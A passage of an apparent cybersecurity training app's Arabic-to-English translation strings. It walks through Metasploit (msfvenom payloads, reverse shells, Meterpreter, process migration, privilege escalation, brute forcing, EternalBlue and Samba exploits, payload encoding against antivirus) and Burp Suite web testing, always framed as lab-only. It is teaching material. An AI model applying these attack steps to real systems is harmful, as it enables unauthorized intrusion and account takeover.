الأساسي": "🔐 Basic network security", "🔢 عناوين IP وSubnetting": "🔢 IP addressing and subnetting", "🛣️ الراوتنج": "🛣️ Routing", "🧱 ACL وقوائم التحكم": "🧱 ACLs and access lists", "🩺 تشخيص الأعطال": "🩺 Troubleshooting"});
  Object.assign(I18N_EN, {"اسحب لترتيب الماشين": "Drag to reorder machine", "رتّب الماشينز بأسهم ⬆ فوق و⬇ تحت، أو اسحب علامة ⠿ جنب الاسم.": "Drag the ⠿ handle next to a machine name to move it up or down.", "ماشينزك بترتيبك": "Your machines, your order", "اتحفظ ترتيب الماشينز": "Machine order saved"});
  Object.assign(I18N_EN, {"⬆ فوق": "⬆ Up", "⬇ تحت": "⬇ Down", "حرّك الماشين لفوق": "Move machine up", "حرّك الماشين لتحت": "Move machine down", "رتّب الماشينز بأسهم ⬆ فوق و⬇ تحت، أو اسحب علامة ⠿ جنب الاسم.": "Reorder machines with the ⬆ Up and ⬇ Down buttons, or drag the ⠿ handle next to the name."});
  Object.assign(I18N_EN, {"Auxiliary يعني إيه": "What Auxiliary means", "Metasploit بالتفصيل: الأساسيات والبحث والإعدادات والـpayloads وmsfvenom والجلسات وأوامر Meterpreter والموديولات المساعدة وهجمات اللاب المشهورة وحل المشاكل. التطبيق على ماشينز اللاب بتاعتك بس.": "Metasploit in detail: the basics, searching, options, payloads, msfvenom, sessions, Meterpreter commands, auxiliary modules, famous lab attacks, and troubleshooting. Practice on your own lab machines only.", "Metasploit بيعمل إيه": "What Metasploit does", "Meterpreter شل عكسي للينكس": "Meterpreter reverse shell for Linux", "Payload يعني إيه": "What a payload means", "Reverse مقابل Bind": "Reverse vs Bind", "Reverse: الجهاز المصاب بيتصل بيك (بيعدي من جدران حماية أكتر). Bind: الجهاز بيفتح بورت وانت تتصل بيه.": "Reverse: the compromised machine connects back to you (gets past more firewalls). Bind: the machine opens a port and you connect to it.", "Staged بيبعت حتة صغيرة تجيب الباقي (meterpreter/reverse_tcp). Stageless كله في حتة واحدة (meterpreter_reverse_tcp).": "Staged sends a small piece that fetches the rest (meterpreter/reverse_tcp). Stageless is all in one piece (meterpreter_reverse_tcp).", "Staged مقابل Stageless": "Staged vs Stageless", "msfvenom بيعمل إيه": "What msfvenom does", "أنا مين وعلى إيه": "Who am I and on what", "أو exploit — نفس النتيجة. وrun -j بيشغله في الخلفية.": "Or exploit — same result. And run -j runs it in the background.", "إطار عمل بيجمع الثغرات الجاهزة (exploits) والحمولات (payloads) وأدوات ما بعد الاختراق في مكان واحد، بدل ما تكتب كل هجوم من الصفر.": "A framework that brings ready-made exploits, payloads, and post-exploitation tools together in one place, instead of writing every attack from scratch.", "إطار هجوم للاب": "An attack framework for the lab", "إعداد عام لكل الموديولات": "A global setting for all modules", "اختيار Payload": "Choosing a payload", "اختيار موديول": "Choosing a module", "الأجهزة المحفوظة": "Saved hosts", "الانتقال لعملية": "Migrating to a process", "البورت اللي هتستنى عليه الاتصال الراجع": "The port you will listen on for the connection back", "البورتات والخدمات المكتشفة": "Discovered ports and services", "التبديل بين المساحات": "Switching between workspaces", "التحقق قبل الهجوم": "Checking before the attack", "الترميز بيغير شكل الكود — للتعليم وفهم كشف الأنتي فايرس": "Encoding changes the shape of the code — for learning and understanding antivirus detection", "الثغرة ما نجحتش: إصدار مختلف، أو بورت مقفول، أو RHOSTS غلط. ابدأ بفحص Nmap من جديد.": "The exploit did not work: a different version, a closed port, or a wrong RHOSTS. Start again with an Nmap scan.", "الخدمات المحفوظة": "Saved services", "الخروج": "Exiting", "الرجوع لورا": "Going back", "العمليات الشغالة": "Running processes", "العنوان اللي الشل العكسي هيتصل بيه — غيّره لعنوان جهازك على شبكة اللاب": "The address the reverse shell will connect to — change it to your machine's address on the lab network", "الـpayload مش مناسب لمعمارية الهدف أو الأنتي فايرس قتله. جرّب payload تاني أو stageless.": "The payload does not fit the target's architecture, or the antivirus killed it. Try another payload or a stageless one.", "القاعدة الذهبية": "The golden rule", "الكود اللي بيتنفذ على الجهاز بعد نجاح الثغرة: شل عادي، أو Meterpreter، أو تنفيذ أمر واحد.": "The code that runs on the machine after the exploit succeeds: a regular shell, Meterpreter, or running a single command.", "الكونسول بطيء": "The console is slow", "اللي عليها Required لازم تتملى قبل التشغيل": "The ones marked Required must be filled in before running", "المساعدة": "Help", "الهجوم فشل من غير رسالة": "The attack failed with no message", "الوضع الهادي من غير بانر — أسرع في الفتح": "Quiet mode with no banner — faster to open", "باب خلفي في سيرفر IRC قديم": "A backdoor in an old IRC server", "بحث برقم CVE": "Searching by CVE number", "بحث بنوع": "Searching by type", "بحث عام": "General search", "بعد الاختيار البرومبت بيتغير لاسم الموديول": "After choosing, the prompt changes to the module name", "بعض الموديولات تقدر تقولك الهدف مصاب ولا لأ من غير هجوم كامل": "Some modules can tell you whether the target is vulnerable without a full attack", "بورت الاستماع": "Listening port", "بورت الهدف": "Target port", "بيجرب طرق معروفة لرفع الصلاحيات على ويندوز اللاب": "Tries known privilege escalation methods on the lab Windows machine", "بيجرب يوزرز وكلمات مرور من ملفاتك على لابك": "Tries usernames and passwords from your files against your lab", "بيحول الشل العادي لـMeterpreter لو أمكن": "Upgrades a regular shell to Meterpreter if possible", "بيخرج من الموديول الحالي من غير ما يقفل الكونسول": "Exits the current module without closing the console", "بيدور في كل الموديولات بالكلمة دي": "Searches all modules for this word", "بيرفع ملف من جهازك لماشين اللاب": "Uploads a file from your machine to the lab machine", "بيشرح الثغرة والأهداف المدعومة والمراجع. اقراه قبل ما تشغل أي حاجة.": "Explains the vulnerability, supported targets, and references. Read it before running anything.", "بيشوف لو FTP بيقبل دخول من غير كلمة مرور": "Checks whether FTP accepts login without a password", "بيعرف إصدار Samba على الهدف": "Identifies the Samba version on the target", "بيفتح شل لينكس عادي جوه الجلسة، وexit للرجوع": "Opens a regular Linux shell inside the session, and exit to go back", "بيفتح واجهة Metasploit. أول مرة بياخد وقت على ما يحمل الموديولات.": "Opens the Metasploit interface. The first time it takes a while to load the modules.", "بيفحص بـNmap ويحفظ النتيجة جوه Metasploit": "Scans with Nmap and saves the result inside Metasploit", "بيفصل شغل كل لاب عن التاني": "Keeps each lab's work separate from the others", "بيفضل ثابت حتى لو غيرت الموديول — يوفر إعادة كتابة": "Stays set even if you change modules — saves retyping", "بيقفل الكونسول وينهي الجلسات المفتوحة": "Closes the console and ends open sessions", "بيقولك الهدف مصاب ولا لأ من غير هجوم": "Tells you whether the target is vulnerable without attacking", "بينزله على جهازك من ماشين اللاب": "Downloads it to your machine from the lab machine", "بينقل الجلسة لعملية برقمها عشان ما تموتش لو العملية الأصلية قفلت": "Migrates the session to a process by its PID so it does not die if the original process closes", "بينهي الجلسة رقم 1": "Ends session number 1", "بيولّد ملفات payload جاهزة بصيغ مختلفة للتدريب في اللاب: ELF للينكس، EXE لويندوز، APK لأندرويد.": "Generates ready payload files in different formats for lab practice: ELF for Linux, EXE for Windows, APK for Android.", "تحديث Metasploit": "Updating Metasploit", "تخمين SSH": "SSH brute forcing", "ترقية شل عادي": "Upgrading a regular shell", "ترميز الـpayload": "Encoding the payload", "تشغيل الكونسول": "Starting the console", "تشغيل الهجوم": "Running the attack", "تصفح الملفات": "Browsing files", "تعليق جلسة والرجوع": "Backgrounding a session and returning", "تنزيل ملف": "Downloading a file", "تنفيذ أوامر عن بعد على بورت 3632": "Remote command execution on port 3632", "توليد ELF للاب": "Generating an ELF for the lab", "ثغرة Samba 3.0.x على Metasploitable": "The Samba 3.0.x vulnerability on Metasploitable", "جلسة فتحت وقفلت بسرعة": "A session opened and closed quickly", "حالة قاعدة البيانات": "Database status", "دخول جلسة": "Entering a session", "دي ثغرة EternalBlue المشهورة": "This is the famous EternalBlue vulnerability", "راجع كل قيمة قبل run، خصوصًا RHOSTS وLHOST": "Review every value before run, especially RHOSTS and LHOST", "رفع الصلاحيات": "Privilege escalation", "رفع ملف": "Uploading a file", "رقم الجلسة اللي عايز تتفاعل معاها": "The number of the session you want to interact with", "شل نظام عادي": "A regular system shell", "عرض الإعدادات": "Showing options", "عرض الجلسات": "Showing sessions", "عرض المتاح للموديول": "Showing what is available for the module", "على كالي التحديث بيجيب exploits جديدة": "On Kali, updating brings new exploits", "على ماشين ويندوز لاب مصابة بس": "Only on a vulnerable lab Windows machine", "عناوين الشبكة على الجهاز المصاب — بداية التحرك الجانبي": "Network addresses on the compromised machine — the start of lateral movement", "عنوان ماشين اللاب اللي هتهاجمها": "The address of the lab machine you will attack", "عنوانك انت": "Your own address", "غالبًا LHOST غلط أو الهدف مش مصاب أصلًا. راجع info وshow options واتأكد من إصدار الخدمة بـNmap.": "Usually LHOST is wrong or the target is not vulnerable at all. Review info and show options, and confirm the service version with Nmap.", "غالبًا بييجي جاهز صح من الموديول": "It usually comes pre-set correctly from the module", "غيّر LHOST لعنوان جهازك": "Change LHOST to your machine's address", "فحص FTP مجهول": "Anonymous FTP check", "فحص SMB": "SMB scanning", "فحص بورتات": "Port scanning", "فحص وحفظ تلقائي": "Scan and save automatically", "فلترة بالنوع والمنصة مع بعض": "Filtering by type and platform together", "قائمة الـpayloads": "The payloads list", "قفل جلسة": "Closing a session", "كشف EternalBlue": "Detecting EternalBlue", "كل الأجهزة اللي فحصتها قبل كده": "All the hosts you have scanned before", "كل الأوامر الأساسية. وhelp وبعده اسم أمر بيشرح الأمر ده.": "All the basic commands. And help followed by a command name explains that command.", "كل العمليات وأرقامها — أساس الانتقال لعملية تانية": "All processes and their PIDs — the basis for migrating to another process", "كل اللي هنا على ماشينز اللاب بتاعتك بس. الـIP في الأوامر هو ماشين اللاب.": "Everything here is for your own lab machines only. The IP in the commands is the lab machine.", "كل اللي يقدر يولده": "Everything it can generate", "كل جلسة برقمها ونوعها والهدف": "Every session with its number, type, and target", "لازم تكون متصلة عشان تحفظ نتائج الفحص": "It must be connected to save scan results", "لقطة شبكة": "Network snapshot", "لو بيانات المدير افتراضية أو ضعيفة": "If the manager credentials are default or weak", "مساحة عمل جديدة": "A new workspace", "مستمع استقبال": "A receiving listener", "مسح إعداد": "Clearing a setting", "مش كل payload ينفع مع كل exploit": "Not every payload works with every exploit", "معلومات الموديول": "Module information", "من جوه Meterpreter: بيرجعك للكونسول والجلسة تفضل عايشة": "From inside Meterpreter: takes you back to the console while the session stays alive", "موديولات مش هجوم مباشر: فحص، تخمين، جمع معلومات. نص شغل Metasploit الحقيقي منها.": "Modules that are not direct attacks: scanning, brute forcing, gathering information. Half of real Metasploit work comes from them.", "نسيت إعداداتك": "You forgot your settings", "هدف الهجوم": "Attack target", "وبعده cd للتنقل وpwd للمجلد الحالي": "Then cd to navigate and pwd for the current directory", "وبعده getuid لمعرفة المستخدم الحالي": "Then getuid to know the current user", "وبعدين set RHOSTS {IP} ثم run": "Then set RHOSTS {IP}, then run", "وبعدين set RHOSTS {IP} ثم run — شل root على طول": "Then set RHOSTS {IP}, then run — a root shell right away", "وبعدين set payload نفس اللي ولدته وset LHOST وLPORT ثم run": "Then set payload to the same one you generated, set LHOST and LPORT, then run", "وبـunsetg للإعداد العام": "And unsetg for a global setting", "وبـworkspace بس بتشوف الكل": "And with workspace alone you see them all", "⚙️ الإعدادات Options": "⚙️ Options", "🎛️ الجلسات Sessions": "🎛️ Sessions", "🎯 هجمات اللاب المشهورة": "🎯 Famous lab attacks", "🐚 أوامر Meterpreter": "🐚 Meterpreter commands", "📘 الأساسيات": "📘 The basics", "📦 الـPayloads": "📦 Payloads", "🔍 البحث واختيار الموديول": "🔍 Searching and choosing a module", "🗄️ قاعدة البيانات والمساحات": "🗄️ Database and workspaces", "🧰 موديولات مساعدة Auxiliary": "🧰 Auxiliary modules", "🩺 مشاكل وحلولها": "🩺 Problems and solutions"});
  Object.assign(I18N_EN, {"🏅 إنجازاتي": "🏅 My Achievements", "شارات وتقدم": "Badges & progress", "شارات بتتكسب من شغلك الحقيقي: خطوات تخلصها، ماشينز تكملها، ونقاط CTF تجمعها. كل شارة بتتفتح لوحدها لما تحقق شرطها.": "Badges earned from your real work: steps you finish, machines you complete, and CTF points you collect. Each badge unlocks itself when you meet its condition.", "🏅 شاراتك:": "🏅 Your badges:", "كل شارة بتتفتح لوحدها لما تحقق شرطها من شغلك الحقيقي في اللاب.": "Each badge unlocks itself when you meet its condition from your real lab work.", "من الإنجازات": "of achievements", "تمت": "Done", "لسه": "Not yet", "أول خطوة": "First Step", "خلّص أول خطوة في أي ماشين": "Finish your first step in any machine", "بداية قوية": "Strong Start", "خلّص 25 خطوة": "Finish 25 steps", "نص الطريق": "Halfway There", "خلّص 50 خطوة": "Finish 50 steps", "مئوية": "Century", "خلّص 100 خطوة": "Finish 100 steps", "وحش اللاب": "Lab Beast", "خلّص 250 خطوة": "Finish 250 steps", "ماشين كاملة": "Complete Machine", "خلّص ماشين واحدة 100%": "Finish one machine 100%", "صديق لينكس": "Linux Friend", "خلّص 50% من ماشين Linux": "Finish 50% of the Linux machine", "عارف الهجمات": "Attack Expert", "خلّص ماشين أشهر الهجمات كلها": "Finish the whole Famous Attacks machine", "المدافع": "The Defender", "خلّص ماشين كشف الهجمات كلها": "Finish the whole Detect & Respond machine", "مهندس شبكات": "Network Engineer", "خلّص ماشين CCNA كلها": "Finish the whole CCNA machine", "سيد Metasploit": "Metasploit Master", "خلّص ماشين Metasploit كلها": "Finish the whole Metasploit machine", "أول علم": "First Flag", "حل أول تحدية CTF": "Solve your first CTF challenge", "صياد أعلام": "Flag Hunter", "اجمع 500 نقطة CTF": "Collect 500 CTF points", "محترف CTF": "CTF Pro", "اجمع 1000 نقطة CTF": "Collect 1000 CTF points", "بطل CTF": "CTF Champion", "حل كل تحديات CTF": "Solve all CTF challenges", "حارس الخزنة": "Vault Keeper", "اعمل خزنتك المشفرة": "Create your encrypted vault", "جامع الماشينز": "Machine Collector", "خلي عندك 5 ماشينز أو أكتر في اللاب": "Have 5 or more machines in the lab"});
  Object.assign(I18N_EN, {"إنجازاتي": "Achievements", "شاراتك وتقدمك في اللاب": "Your badges and lab progress"});
  Object.assign(I18N_EN, {"🟠 Burp Suite": "🟠 Burp Suite", "اختبار أمان ويب": "Web security testing", "Burp Suite من الصفر: ربط المتصفح والشهادة، Proxy وRepeater وIntruder، وهجمات ويب تطبيقية على لابات آمنة بس (DVWA وJuice Shop وPortSwigger Academy). ممنوع على أي موقع حقيقي من غير تصريح مكتوب.": "Burp Suite from scratch: browser setup and the certificate, Proxy, Repeater and Intruder, and hands-on web attacks on safe labs only (DVWA, Juice Shop and PortSwigger Academy). Never on any real site without written permission.", "📘 إيه هو Burp Suite": "📘 What is Burp Suite", "Burp بيعمل إيه": "What Burp does", "بروكسي بيقف بين المتصفح والموقع: بيمسك كل طلب ورد، وبيخليك تشوفهم وتعدّلهم قبل ما يوصلوا. دي الأداة الأساسية في اختبار أمان الويب.": "A proxy that sits between the browser and the site: it catches every request and response and lets you view and edit them before they arrive. It is the core tool of web security testing.", "ليه بتاع الويب بالذات": "Why it is the web tool", "لأن أغلب ثغرات الويب بتظهر لما تعدّل الطلب بإيدك: تغيّر رقم، تضيف علامة، تشيل باراميتر. المتصفح العادي ما بيديكش التحكم ده.": "Because most web flaws appear when you edit the request by hand: change a number, add a quote, remove a parameter. A normal browser never gives you that control.", "Community ولا Professional": "Community vs Professional", "المجاني Community كفاية للتعلم والشغل اليدوي كله تقريبًا. Professional بيضيف Scanner تلقائي كامل وIntruder سريع وCollaborator، وIntruder في المجاني بطيء عمدًا.": "The free Community edition is enough for learning and almost all manual work. Professional adds a full automatic Scanner, a fast Intruder and Collaborator; Intruder in the free edition is deliberately slow.", "القاعدة الذهبية": "The golden rule", "كل اللي هنا على لاباتك انت أو منصات تدريب مصرح بيها بس: DVWA وJuice Shop وPortSwigger Web Security Academy. أي موقع حقيقي من غير تصريح مكتوب = ممنوع.": "Everything here is only for your own labs or authorized training platforms: DVWA, Juice Shop and the PortSwigger Web Security Academy. Any real site without written permission is off-limits.", "خريطة الأدوات": "Map of the tools", "Proxy للمسك، Target لخريطة الموقع، Repeater لإعادة الإرسال، Intruder للأتمتة، Decoder لفك الترميز، Comparer للمقارنة. هنتعلمهم واحدة واحدة.": "Proxy to intercept, Target for the site map, Repeater to resend, Intruder to automate, Decoder to decode, Comparer to compare. We will learn them one by one.", "⬇️ التثبيت والإعداد": "⬇️ Install and setup", "نزّل Burp Community": "Download Burp Community", "نزّل النسخة المجانية لنظامك من موقع PortSwigger الرسمي. على كالي هو موجود أصلًا غالبًا.": "Download the free edition for your system from the official PortSwigger site. On Kali it is usually already installed.", "مشروع مؤقت ولا محفوظ": "Temporary vs saved project", "Temporary project بيتمسح لما تقفل، ومناسب للتجربة السريعة. المشروع المحفوظ على القرص بيخلي شغلك وتاريخك موجودين، استخدمه في أي شغل بجد.": "A temporary project is wiped when you close it and suits quick experiments. A project saved on disk keeps your work and history; use it for any real work.", "جولة في الواجهة": "Tour of the interface", "التبويبات فوق: Dashboard وTarget وProxy وIntruder وRepeater وSequencer وDecoder وComparer وExtensions وSettings. كل تبويب أداة لوحده.": "The tabs on top: Dashboard, Target, Proxy, Intruder, Repeater, Sequencer, Decoder, Comparer, Extensions and Settings. Each tab is its own tool.", "الإعدادات اللي تهمك أول مرة": "Settings that matter first", "اتأكد إن البروكسي شغال على 127.0.0.1 وبورت 8080. ده العنوان اللي المتصفح هيبعت عليه الترافيك.": "Make sure the proxy is listening on 127.0.0.1 port 8080. That is the address the browser will send traffic to.", "احفظ شغلك": "Save your work", "احفظ المشروع كل شوية. لو Burp قفل فجأة وانت في مشروع مؤقت، كل التاريخ بيضيع.": "Save the project regularly. If Burp closes suddenly in a temporary project, all history is lost.", "🌐 ربط المتصفح والشهادة": "🌐 Browser setup and the certificate", "أسهل طريق: Burp Browser": "Easiest path: Burp Browser", "متصفح جاهز مربوط بالبروكسي والشهادة متثبتة فيه. ابدأ بيه وانت بتتعلم، ووفّر على نفسك الإعداد اليدوي.": "A ready browser already wired to the proxy with the certificate installed. Start with it while learning and skip the manual setup.", "Firefox يدويًا": "Firefox manually", "حط HTTP Proxy على 127.0.0.1 وبورت 8080، وعلّم على استخدام نفس البروكسي لـHTTPS.": "Set the HTTP proxy to 127.0.0.1 port 8080 and tick using the same proxy for HTTPS.", "FoxyProxy يريّحك": "FoxyProxy saves effort", "إضافة FoxyProxy بتخليك تشغّل وتطفي البروكسي بضغطة، بدل ما تدخل الإعدادات كل مرة. اعمل بروفايل اسمه Burp على 127.0.0.1:8080.": "The FoxyProxy add-on lets you toggle the proxy with one click instead of opening settings each time. Make a profile named Burp on 127.0.0.1:8080.", "شهادة CA عشان HTTPS": "CA certificate for HTTPS", "افتح العنوان ده من المتصفح المربوط ونزّل شهادة CA، وبعدين استوردها في المتصفح كسلطة شهادات موثوقة. من غيرها كل موقع HTTPS هيطلع تحذير.": "Open that address from the proxied browser, download the CA certificate, then import it into the browser as a trusted authority. Without it every HTTPS site shows a warning.", "اتأكد إن الربط شغال": "Verify the connection", "افتح أي موقع من المتصفح المربوط، وبص في Proxy > HTTP history. لو الطلبات بتظهر هناك، الربط سليم.": "Open any site in the proxied browser and look at Proxy > HTTP history. If requests appear there, the setup works.", "اقفل Intercept وانت بتتصفح عادي": "Turn Intercept off while browsing", "لو Intercept شغال وانت مش واخد بالك، كل طلب هيقف يستناك والمتصفح هيبان مهنج. شغّله بس وانت قاصد تمسك طلب.": "If Intercept is on and you forget, every request stops waiting for you and the browser looks frozen. Turn it on only when you mean to catch a request.", "📨 HTTP اللي لازم تفهمه": "📨 The HTTP you must understand", "الطلب شكله إيه": "What a request looks like", "أول سطر: الطريقة والمسار والباراميترز. بعده هيدرز زي Host وCookie، وسطر فاضي، وبعدين الجسم لو في بيانات مبعوتة.": "First line: method, path and parameters. Then headers like Host and Cookie, a blank line, then the body if data is sent.", "GET وPOST": "GET vs POST", "GET بيطلب بيانات والباراميترز باينة في العنوان. POST بيبعت بيانات في الجسم، زي تسجيل الدخول والنماذج. الاتنين بيتعدلوا في Burp عادي.": "GET asks for data with parameters visible in the URL. POST sends data in the body, like logins and forms. Both can be edited in Burp.", "الهيدرز المهمة": "Headers that matter", "Host بيقول الموقع، Cookie بيحمل جلستك، Authorization بيحمل توكن الدخول. تعديل أي واحد فيهم ممكن يغيّر رد السيرفر.": "Host names the site, Cookie carries your session, Authorization carries your access token. Editing any of them can change the server response.", "الكوكيز والجلسة": "Cookies and the session", "السيرفر بيعرفك من كوكي الجلسة. لو غيّرت قيمتها أو شلتها، ممكن تبقى مستخدم تاني أو تخرج بره الحساب. جرّب على اللاب بس.": "The server knows you by the session cookie. Changing or removing its value can make you another user or log you out. Try it only on the lab.", "أكواد الرد": "Response status codes", "200 نجاح، 302 تحويل لصفحة تانية (غالبًا بعد تسجيل دخول)، 403 ممنوع، 404 مش موجود، 500 غلطة في السيرفر ودي علامة تستاهل التحقيق.": "200 success, 302 redirect (often after login), 403 forbidden, 404 not found, 500 server error — and that one is worth investigating.", "الباراميترز هي الملعب": "Parameters are the playground", "أي قيمة جاية من عندك، السيرفر المفروض ما يثقش فيها. شغلك في Burp إنك تغيّر القيم دي وتشوف السيرفر هيتصرف إزاي.": "Any value coming from you should not be trusted by the server. Your job in Burp is to change those values and watch how the server reacts.", "🕸️ Proxy وIntercept": "🕸️ Proxy and Intercept", "امسك طلب": "Catch a request", "شغّل Intercept واعمل أي حركة في المتصفح. الطلب هيقف قدامك قبل ما يوصل للسيرفر، وتقدر تقراه وتعدّله.": "Turn Intercept on and do anything in the browser. The request stops in front of you before reaching the server, ready to read and edit.", "Forward وDrop": "Forward and Drop", "Forward بيمرر الطلب بعد تعديلك، وDrop بيرميه ومبيوصلش أصلًا. جرّب ترمي طلب وتشوف الموقع هيعمل إيه من غيره.": "Forward sends the request after your edit; Drop discards it so it never arrives. Try dropping a request and see what the site does without it.", "عدّل وانت واقف": "Edit while it is held", "غيّر قيمة باراميتر في الطلب الممسوك وبعدين Forward. دي أسرع طريقة تحس بيها إنك متحكم في الترافيك فعلًا.": "Change a parameter value in the held request, then Forward. It is the fastest way to feel real control over the traffic.", "HTTP History": "HTTP History", "كل طلب عدى على البروكسي متسجل هنا حتى لو Intercept مقفول. من هنا بتبعت أي طلب لـRepeater أو Intruder بكليك يمين.": "Every request through the proxy is recorded here even with Intercept off. From here you send any request to Repeater or Intruder with a right-click.", "Scope وفلترة الترافيك": "Scope and filtering traffic", "حدّد نطاق اللاب بس، وبعدين فلتر التاريخ على In-scope items only. كده الزحمة بتاعة المواقع التانية بتختفي وتركيزك بيبقى على الهدف.": "Define only the lab as scope, then filter history to in-scope items only. Noise from other sites disappears and your focus stays on the target.", "قواعد Intercept الذكية": "Smart intercept rules", "من إعدادات البروكسي تقدر تخلي Intercept يمسك بس طلبات النطاق بتاعك أو الطرق اللي تهمك، بدل ما يقف على كل صورة وملف.": "In proxy settings you can make Intercept catch only your scope or the methods you care about, instead of stopping on every image and file.", "🎯 Target وSite Map": "🎯 Target and Site Map", "خريطة الموقع بتتبني لوحدها": "The site map builds itself", "كل ما تتصفح اللاب من المتصفح المربوط، Burp بيرسم شجرة الصفحات والملفات اللي شافها. اتصفح الموقع كله الأول قبل أي هجوم.": "As you browse the lab through the proxied browser, Burp draws a tree of pages and files it has seen. Browse the whole site before any attack.", "اكتشف الصفحات المخفية": "Find hidden pages", "بص على المسارات اللي ظهرت في الخريطة ومش باينة في القوائم، زي صفحات إدارة أو ملفات قديمة. دي غالبًا أضعف حتة.": "Look for paths in the map that do not appear in menus, like admin pages or old files. That is often the weakest spot.", "الباراميترز في الخريطة": "Parameters in the map", "كل طلب في الخريطة بيوريك باراميترزاته. اعمل قائمة بالباراميترز اللي بتاخد أرقام أو نصوص، دي اللي هتجرب عليها بعدين.": "Each request in the map shows its parameters. Make a list of parameters taking numbers or text; those are what you will test later.", "Issue definitions في Professional": "Issue definitions in Professional", "في النسخة المدفوعة الـScanner بيعلّم على الثغرات في الخريطة. في المجاني انت اللي بتدور بعينك، وده بيعلمك أكتر أصلًا.": "In the paid edition the Scanner marks vulnerabilities in the map. In the free one you hunt with your own eyes, which teaches you more anyway.", "🔁 Repeater قلب الشغل": "🔁 Repeater, the heart of the work", "ابعت طلب لـRepeater": "Send a request to Repeater", "من أي طلب في التاريخ، كليك يمين Send to Repeater أو اختصار Ctrl+R. كده عندك نسخة تقدر تعدّل وتبعت منها براحتك.": "From any request in history, right-click Send to Repeater or press Ctrl+R. Now you have a copy you can edit and resend freely.", "عدّل وابعت وشوف الرد": "Edit, send, read the response", "غيّر قيمة واحدة بس كل مرة وابعت، وقارن الرد. تغيير واحد في المرة هو اللي بيخليك تعرف إيه اللي عمل الفرق.": "Change one value at a time and send, then compare the response. One change at a time is how you know what made the difference.", "سمّي التبويبات": "Name your tabs", "كليك يمين على تبويب Repeater وسمّيه باسم التجربة، زي login-bypass أو idor-test. بعد ساعة شغل هتشكر نفسك.": "Right-click a Repeater tab and name it after the experiment, like login-bypass or idor-test. After an hour of work you will thank yourself.", "بص على الرد بذكاء": "Read responses smartly", "قارن طول الرد وكوده والمحتوى بين المحاولات. رد أطول أو كود مختلف أو رسالة جديدة = علامة إن تعديلك عمل حاجة.": "Compare response length, status code and content between attempts. A longer response, a different code or a new message means your edit did something.", "Render وPretty": "Render and Pretty", "تبويب Render بيوريك الرد كصفحة، وPretty بيرتب الكود. استخدمهم لما الرد يكون HTML أو JSON طويل ومش مقروء.": "The Render tab shows the response as a page and Pretty formats the code. Use them when the response is long unreadable HTML or JSON.", "💣 Intruder والأتمتة": "💣 Intruder and automation", "Intruder بيعمل إيه": "What Intruder does", "بياخد طلب ويبدّل قيم معلمة بعلامات § من قائمة كلمات، ويبعت نسخ كتير تلقائيًا. من التاريخ ابعت الطلب بـCtrl+I.": "It takes a request, swaps values marked with § from a wordlist, and sends many copies automatically. Send the request from history with Ctrl+I.", "Sniper قناص": "Sniper", "مكان واحد بيتبدل بقيم القائمة واحدة ورا التانية. مناسب لتخمين باراميتر واحد زي رقم منتج أو كلمة مرور ليوزر معروف، على اللاب بس.": "One position replaced by list values one after another. Good for guessing a single parameter like a product number or a password for a known user, on the lab only.", "Battering Ram": "Battering Ram", "نفس القيمة بتتحط في كل الأماكن المعلمة في نفس الطلب. ينفع لما اليوزر والباسورد ممكن يكونوا نفس الكلمة في اللاب.": "The same value goes into every marked position in the same request. Useful when username and password might be the same word in the lab.", "Pitchfork": "Pitchfork", "قائمتين ماشيين مع بعض سطر بسطر: يوزر من الأولى وباسورد من التانية بنفس الترتيب. مناسب لقوائم أزواج جاهزة.": "Two lists move together line by line: a user from the first and a password from the second in the same order. Good for ready-made pairs.", "Cluster Bomb": "Cluster Bomb", "كل تركيبات القوائم مع بعض: كل يوزر مع كل باسورد. أقوى واحد وعدد الطلبات بيكبر بسرعة، فاحسبها قبل ما تبدأ.": "Every combination of the lists: every user with every password. The strongest type, and request count grows fast, so calculate before starting.", "اقرأ النتائج صح": "Read results correctly", "رتّب النتائج حسب طول الرد أو الكود. الصف اللي شكله مختلف عن الباقيين هو غالبًا اللي نجح، افتحه وقارنه.": "Sort results by response length or status code. The row that looks different from the rest is usually the one that worked; open and compare it.", "بطء المجاني": "Free edition slowness", "Intruder في Community بطيء عمدًا، فخلي قوائمك صغيرة ومركزة وانت بتتعلم. المهارة في اختيار القائمة مش في حجمها.": "Intruder in Community is deliberately slow, so keep your lists small and focused while learning. The skill is choosing the list, not its size.", "🧩 Decoder وComparer وSequencer": "🧩 Decoder, Comparer and Sequencer", "Decoder يفك الترميز": "Decoder decodes", "الصق أي نص مرمز واختار الفك: Base64 أو URL أو Hex أو HTML. لو شفت قيمة شبه aGVsbG8= في كوكي، دي غالبًا Base64.": "Paste any encoded text and pick the decode: Base64, URL, Hex or HTML. A value like aGVsbG8= in a cookie is usually Base64.", "الترميز رايح جاي": "Encode back and forth", "بعد ما تفك وتعدّل، رمّز تاني بنفس الطريقة وحط القيمة في الطلب من Repeater. كده بتعدّل بيانات السيرفر فاكرها مقفولة.": "After decoding and editing, encode again the same way and put the value into the request in Repeater. That is how you edit data the server thought was sealed.", "Comparer يقارن ردين": "Comparer diffs two responses", "ابعت ردين لـComparer وهيعلّم على الفروق حرف حرف. ممتاز لما رد النجاح والفشل شبه بعض ومش شايف الفرق بعينك.": "Send two responses to Comparer and it highlights the differences character by character. Great when success and failure look alike to your eye.", "Sequencer يفحص التوكنز": "Sequencer tests tokens", "بيجمع عينات كتير من توكن جلسة أو إعادة تعيين كلمة مرور ويحكم على عشوائيتها. توكن متوقع = حسابات تتسرق.": "It collects many samples of a session or password-reset token and judges their randomness. A predictable token means accounts get stolen.", "⚔️ هجمات ويب على اللاب": "⚔️ Web attacks on the lab", "جهّز لابك الآمن": "Set up your safe lab", "كل اللي جاي يتعمل على اللابات دي بس. DVWA وJuice Shop بيشتغلوا عندك محليًا، وAcademy لابات جاهزة من PortSwigger نفسها.": "Everything below is only for these labs. DVWA and Juice Shop run locally on your machine, and the Academy labs are hosted by PortSwigger itself.", "SQL Injection الفكرة": "SQL Injection, the idea", "لو السيرفر بيبني استعلام قاعدة بيانات بنص من عندك، علامة الاقتباس ممكن تكسّر الاستعلام وتغيّر معناه. جرّبها في حقل دخول اللاب من Repeater.": "If the server builds a database query from your text, a quote can break the query and change its meaning. Try it in the lab login field from Repeater.", "SQL Injection علامة النجاح والدفاع": "SQL Injection, success sign and defense", "النجاح: دخول من غير بيانات صح أو بيانات زيادة ظهرت أو رسالة خطأ قاعدة بيانات. الدفاع: Prepared Statements وعدم دمج نص المستخدم في الاستعلام أبدًا.": "Success: logging in without valid credentials, extra data appearing, or a database error. Defense: prepared statements and never concatenating user text into queries.", "XSS الفكرة": "XSS, the idea", "لو الموقع بيعرض نصك في الصفحة من غير تنقية، ممكن 